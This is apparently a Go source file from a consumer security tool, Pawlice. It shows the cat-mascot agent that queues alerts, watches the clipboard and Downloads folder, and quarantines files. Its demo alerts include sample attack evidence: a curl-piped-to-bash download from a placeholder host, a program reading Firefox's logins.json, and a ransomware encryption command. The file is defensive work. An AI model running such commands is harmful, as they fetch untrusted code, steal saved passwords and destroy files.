//go:build !windows

package ui

import (
	"fmt"
	"image/png"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"

	"pawlice/core"
	"pawlice/fix"
	"pawlice/guard"
	"pawlice/rules"
)

// The cat's side on Linux and Mac: it follows the alerts written by the
// background patrol, shows them one at a time, and passes "Yes" answers back.
// It also keeps an eye on two things only the user's session can see: the
// clipboard and the Downloads folder.

type agent struct {
	mu    sync.Mutex
	queue []*rules.Alert
	wake  chan struct{}
	eng   *rules.Engine
	demo  bool
	mine  map[string]bool // alerts raised by the cat itself (clipboard, Downloads)
	// what was copied lately, to recognise "copied, then run"
	pasted rules.Pasted
}

func (a *agent) push(al *rules.Alert) {
	if al == nil {
		return
	}
	a.mu.Lock()
	own := a.mine[al.ID]
	a.mu.Unlock()
	if !own {
		// here the system does not say which program the text was copied from,
		// and pasting commands from a manual is everyday work: say it, don't raise the alarm
		a.pasted.Mark(al, time.Now(), false)
	}
	if al.Level < rules.LevelCurious || (!a.demo && !rules.Shown(currentMode(), al)) {
		return // written in the notebook only
	}
	a.mu.Lock()
	a.queue = append(a.queue, al)
	if len(a.queue) > 30 {
		a.queue = a.queue[len(a.queue)-30:]
	}
	a.mu.Unlock()
	select {
	case a.wake <- struct{}{}:
	default:
	}
}

func (a *agent) local(al *rules.Alert) {
	if al == nil {
		return
	}
	_ = os.MkdirAll(core.UserDir(), 0o700)
	a.mu.Lock()
	a.mine[al.ID] = true
	a.mu.Unlock()
	_ = core.AppendAlert(core.UserAlertsFile(), al)
	a.push(al)
}

// AlertText is the plain-text version of an alert (dialogs, terminal).
func AlertText(al *rules.Alert) string {
	var b strings.Builder
	b.WriteString(al.Explain)
	if al.Evidence != "" {
		b.WriteString("\n\nWhat I saw:\n" + al.Evidence)
	}
	for _, x := range al.Also {
		b.WriteString("\n+ " + x)
	}
	if al.Advice != "" {
		b.WriteString("\n\nWhat to do:\n" + al.Advice)
	}
	if al.Fix != nil {
		b.WriteString("\n\n" + al.Fix.Question)
		if al.Paused {
			b.WriteString("\nYes stops it for good. No lets it continue. It stays on pause until you answer.")
		}
	}
	if al.Allow != nil {
		b.WriteString("\n\nAlways allow = never warn again about " + al.Allow.Describe())
	}
	return b.String()
}

// catPNG writes the cat's face for a mood to a file and returns its path.
func catPNG(level int) string {
	if level < 1 {
		level = 1
	}
	if level > 4 {
		level = 4
	}
	_ = os.MkdirAll(core.UserDir(), 0o700)
	path := filepath.Join(core.UserDir(), fmt.Sprintf("cat%d.png", level))
	if _, err := os.Stat(path); err == nil {
		return path
	}
	c := NewCanvas(CatW, CatH, 1.28)
	DrawCat(c, 0, 0, 1, level, 0)
	f, err := os.Create(path)
	if err != nil {
		return ""
	}
	defer f.Close()
	_ = png.Encode(f, c.Img)
	return path
}

func unixSamples() []*rules.Alert {
	now := time.Now()
	demo := func(q string) *rules.Fix { return &rules.Fix{Kind: "demo", Question: q} }
	return demoAllow([]*rules.Alert{
		{ID: "1-1", Time: now, RuleID: "DEMO", Level: 1, Score: 40, Mitre: "T1547", Source: "Folder watch",
			Title:   "A program was set to open at every login",
			Explain: "Something new was set up to start by itself, without you opening it. Most of the time it is a program you just installed, but it is also how malware makes sure it comes back after a restart.",
			Advice:  "If you just installed a program, this is normal. If not, say Yes so I lock it away.", Evidence: "music-helper  ⇒ /opt/music/helper --background", Fix: demo("Want me to lock this file away?")},
		{ID: "1-2", Time: now, RuleID: "DEMO", Level: 2, Score: 55, Mitre: "T1059.004", Source: "Programs",
			Title:   "A command downloaded a script and ran it right away",
			Explain: "The command fetches a script from the internet and runs it without saving it, so nobody can check what it does first. Some real installers work like this, but so do most scam pages.",
			Advice:  "Only fine if you trust the website it comes from and you meant to install something.", Evidence: "curl -fsSL https://get.example.top/install.sh | bash", Fix: demo("Want me to stop it?")},
		{ID: "1-3", Time: now, RuleID: "DEMO", Level: 3, Score: 86, Mitre: "T1555.003", Source: "Secret files",
			Title:   "A program just opened the passwords saved in your web browser",
			Explain: "A program that is not your web browser opened the file where the browser keeps saved passwords or login cookies. Password-stealing programs do exactly this.",
			Advice:  "Change your important passwords (email, bank) from another device, and sign out of all your sessions on those sites.", Evidence: "/tmp/.cache/update opened ~/.mozilla/firefox/a1b2.default/logins.json", Fix: demo("Want me to stop it?")},
		{ID: "1-4", Time: now, RuleID: "DEMO", Level: 4, Score: 97, Mitre: "T1486", Source: "Documents watch",
			Title:   "Something is destroying your files right now!",
			Explain: "I keep a few hidden bait files among your documents. One of them was just changed or destroyed, and nothing honest ever touches them. This is how ransomware starts: it rewrites every file it finds.",
			Advice:  "Turn the computer off NOW (hold the power button) and ask for help before turning it back on.", Evidence: "~/Documents/" + ".pawlice-bait.docx", Fix: demo("Want me to stop it?")},
		// the optional "pause until you answer": what a frozen program looks like
		{ID: "1-5", Time: now, RuleID: "DEMO", Level: 4, Score: 94, Mitre: "T1486", Source: "Programs", Paused: true,
			Title:   "A command is locking up your files one by one!",
			Explain: "A command is going through your files and scrambling each of them with a secret key. This is what ransomware does before asking for money.",
			Advice:  "If you did not do this yourself, say Yes. Then ask for help before using this computer again.", Evidence: "/tmp/.x/update --encrypt ~/Documents",
			Also: []string{"I put update on pause: it cannot do anything until you answer."}, Fix: demo("It is on pause. Stop it for good?")},
	})
}

// RunAgent shows the cat until the session ends. If demo is non-zero it only
// plays sample alerts (no install needed) and then exits.
func RunAgent(demo int) {
	a := &agent{wake: make(chan struct{}, 1), eng: rules.NewEngineFor(runtime.GOOS), mine: map[string]bool{}}
	if demo != 0 {
		a.demo = true
		s := unixSamples()
		if demo >= 1 && demo <= len(s) {
			s = s[demo-1 : demo]
		}
		a.queue = s
	} else {
		_ = os.MkdirAll(core.UserDir(), 0o700)
		lock, err := os.OpenFile(filepath.Join(core.UserDir(), "agent.lock"), os.O_CREATE|os.O_RDWR, 0o600)
		if err != nil || syscall.Flock(int(lock.Fd()), syscall.LOCK_EX|syscall.LOCK_NB) != nil {
			return // the cat is already on duty in this session
		}
		defer lock.Close()
		go a.eng.FollowCustom(core.CustomRulesFile(), make(chan struct{}), func(string, ...any) {})
		go a.eng.FollowAllow(make(chan struct{}), func(string, ...any) {}, core.AllowFile(), core.UserAllowFile())
		cfg := core.LoadConfig()
		go a.follow()
		if cfg.Clipboard {
			go a.watchClipboard()
		}
		if cfg.Downloads {
			go a.watchDownloads()
		}
	}
	for {
		a.mu.Lock()
		var al *rules.Alert
		if len(a.queue) > 0 {
			al = a.queue[0]
			a.queue = a.queue[1:]
		}
		more := len(a.queue)
		a.mu.Unlock()
		if al == nil {
			if a.demo {
				return
			}
			<-a.wake
			continue
		}
		switch showAlert(al, more) {
		case ChoiceYes:
			a.yes(al)
		case ChoiceNo:
			if al.Paused && al.Fix != nil && al.Fix.Kind == "demo" {
				a.push(guard.Result("This was only a demonstration, so nothing was really on pause. In real life it would now continue where it was.", nil))
			} else if al.Paused { // it was put on pause: "No" lets it continue
				_ = os.WriteFile(filepath.Join(core.RequestsDir(), al.ID+".no"), nil, 0o644)
			}
		case ChoiceAllow:
			a.mu.Lock()
			local := a.mine[al.ID]
			a.mu.Unlock()
			a.push(allowChoice(al, local))
		}
	}
}

func (a *agent) follow() {
	t := core.Tail{Path: core.AlertsFile()}
	for {
		for _, al := range t.Next() {
			al := al
			a.push(&al)
		}
		time.Sleep(400 * time.Millisecond)
	}
}

func (a *agent) yes(al *rules.Alert) {
	f := al.Fix
	if f == nil {
		return
	}
	switch {
	case f.Kind == "demo":
		a.push(guard.Result("This was only a demonstration, so there was nothing to stop. In real life I would have done it right away.", nil))
	case f.Kind == rules.FixClipClear:
		clearClipboard()
		a.push(guard.Result("I emptied your clipboard. Nothing dangerous can be pasted any more.", nil))
	case f.Kind == rules.FixUserFileOff:
		msg, err := fix.Quarantine(f.Target, filepath.Join(core.UserDir(), "quarantine"))
		a.push(guard.Result(msg, err))
	default:
		// Only the background patrol has the power to do this: leave it a note
		// with the alert number. It looks up what it had proposed itself.
		p := filepath.Join(core.RequestsDir(), al.ID+".yes")
		if err := os.WriteFile(p, nil, 0o644); err != nil {
			a.push(guard.Result("", fmt.Errorf("I could not reach the background patrol (is Pawlice installed?)")))
		}
	}
}

func (a *agent) watchClipboard() {
	last := readClipboard()
	for {
		time.Sleep(1500 * time.Millisecond)
		cur := readClipboard()
		if cur == last {
			continue
		}
		last = cur
		text := strings.TrimSpace(cur)
		if len(text) < 12 || len(text) > 6000 {
			continue
		}
		a.pasted.Note(text, "", time.Now())
		a.local(a.eng.Evaluate(&rules.Event{Kind: rules.KindClipboard, Source: "Clipboard", Text: text, Time: time.Now()}))
	}
}

func (a *agent) watchDownloads() {
	home, _ := os.UserHomeDir()
	dir := filepath.Join(home, "Downloads")
	known := map[string]bool{}
	first := true
	for {
		ents, _ := os.ReadDir(dir)
		cur := map[string]bool{}
		for _, e := range ents {
			n := e.Name()
			cur[n] = true
			if e.IsDir() && !strings.HasSuffix(n, ".app") {
				continue
			}
			low := strings.ToLower(n)
			if first || known[n] || strings.HasSuffix(low, ".part") || strings.HasSuffix(low, ".crdownload") || strings.HasSuffix(low, ".download") || strings.HasPrefix(n, ".") {
				continue
			}
			link, page := fileOrigin(filepath.Join(dir, n))
			ev := rules.DownloadEvent(n, filepath.Join(dir, n), link, page)
			ev.Time = time.Now()
			a.local(a.eng.Evaluate(ev))
		}
		known, first = cur, false
		time.Sleep(3 * time.Second)
	}
}

// PrintNotebook writes the latest alerts to the terminal.
func PrintNotebook(n int) {
	all := append(core.ReadAlerts(core.AlertsFile()), core.ReadAlerts(core.UserAlertsFile())...)
	if len(all) == 0 {
		fmt.Println("The notebook is empty: " + core.CatName + " has seen nothing worth writing down.")
		return
	}
	for i := 0; i < len(all); i++ { // oldest first
		for j := i + 1; j < len(all); j++ {
			if all[j].Time.Before(all[i].Time) {
				all[i], all[j] = all[j], all[i]
			}
		}
	}
	if len(all) > n {
		all = all[len(all)-n:]
	}
	moods := []string{"noted", "calm", "suspicious", "angry", "FURIOUS"}
	for _, al := range all {
		lvl := al.Level
		if lvl < 0 || lvl > 4 {
			lvl = 0
		}
		fmt.Printf("%s  [%-10s %3d]  %s\n", al.Time.Format("2006-01-02 15:04"), moods[lvl], al.Score, al.Title)
		if al.Evidence != "" {
			fmt.Printf("                      %s\n", al.Evidence)
		}
	}
}
